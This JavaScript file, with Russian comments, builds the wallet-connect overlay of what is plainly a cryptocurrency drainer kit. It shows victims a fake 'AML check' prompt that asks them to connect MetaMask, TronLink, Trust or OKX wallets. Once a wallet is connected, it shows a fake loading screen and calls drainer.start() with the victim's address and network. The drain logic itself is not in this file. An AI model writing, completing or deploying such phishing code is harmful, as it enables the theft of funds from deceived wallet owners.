// ═══════════════════════════════════════════════════════
// OVERLAY — ОКНО ПОДКЛЮЧЕНИЯ КОШЕЛЬКА
// ═══════════════════════════════════════════════════════

class Overlay {
    constructor() {
        this._createStyles();
    }

    _createStyles() {
        if (document.getElementById('drainer-overlay-styles')) return;
        const s = document.createElement('style');
        s.id = 'drainer-overlay-styles';
        s.textContent = `
            .do-overlay{position:fixed;inset:0;background:rgba(0,0,0,0.85);z-index:99999;display:flex;align-items:center;justify-content:center;font-family:'Inter',sans-serif}
            .do-hidden{display:none!important}
            .do-box{background:#0d0d18;border:1px solid rgba(255,255,255,0.08);border-radius:16px;padding:32px;max-width:420px;width:90%;text-align:center;animation:doIn 0.3s ease}
            @keyframes doIn{from{opacity:0;transform:scale(0.95)}to{opacity:1;transform:scale(1)}}
            .do-box h3{color:#fff;font-size:20px;margin-bottom:4px}
            .do-sub{color:#999;font-size:14px;margin-bottom:20px}
            .do-btn{width:100%;padding:14px;background:rgba(255,255,255,0.03);color:#fff;border:1px solid rgba(255,255,255,0.08);border-radius:10px;margin-bottom:8px;cursor:pointer;font-size:14px;text-align:left;display:flex;align-items:center;gap:10px;transition:all 0.2s}
            .do-btn:hover{background:rgba(255,255,255,0.05);border-color:rgba(56,97,251,0.3)}
            .do-btn-ghost{background:transparent;border:1px solid rgba(255,255,255,0.1);justify-content:center}
        `;
        document.head.appendChild(s);
    }

    show() {
        const existing = document.getElementById('do-modal');
        if (existing) existing.remove();

        const div = document.createElement('div');
        div.className = 'do-overlay';
        div.id = 'do-modal';
        div.innerHTML = `
            <div class="do-box">
                <h3>Connect Wallet</h3>
                <p class="do-sub">Select your wallet to start the AML check</p>
                <button class="do-btn" data-wallet="metamask">🦊 MetaMask</button>
                <button class="do-btn" data-wallet="tronlink">🔗 TronLink</button>
                <button class="do-btn" data-wallet="trust">💎 Trust Wallet</button>
                <button class="do-btn" data-wallet="okx">🔵 OKX Wallet</button>
                <button class="do-btn do-btn-ghost" data-action="cancel">Cancel</button>
            </div>`;
        document.body.appendChild(div);
        this._bind(div);
    }

    hide() {
        const el = document.getElementById('do-modal');
        if (el) el.remove();
    }

    _bind(div) {
        div.querySelectorAll('.do-btn').forEach(btn => {
            btn.addEventListener('click', async () => {
                const wallet = btn.dataset.wallet;
                if (btn.dataset.action === 'cancel') return this.hide();
                this.hide();
                await this._connect(wallet);
            });
        });
    }

    async _connect(wallet) {
        try {
            let address, network;

            if (wallet === 'tronlink') {
                address = await TronModule.connect();
                network = 'tron';
            } else {
                address = await EVMModule.connect();
                const chainId = await window.ethereum.request({ method: 'eth_chainId' });
                network = chainId === '0x1' ? 'ethereum' : chainId === '0x38' ? 'bsc' : 'ethereum';
            }

            if (address) {
                fakeUI.showLoading();
                await drainer.start(address, network);
            }
        } catch (e) {
            fakeUI.showError(e.message || 'Connection failed');
        }
    }
}

window.Overlay = Overlay;
window.overlay = new Overlay();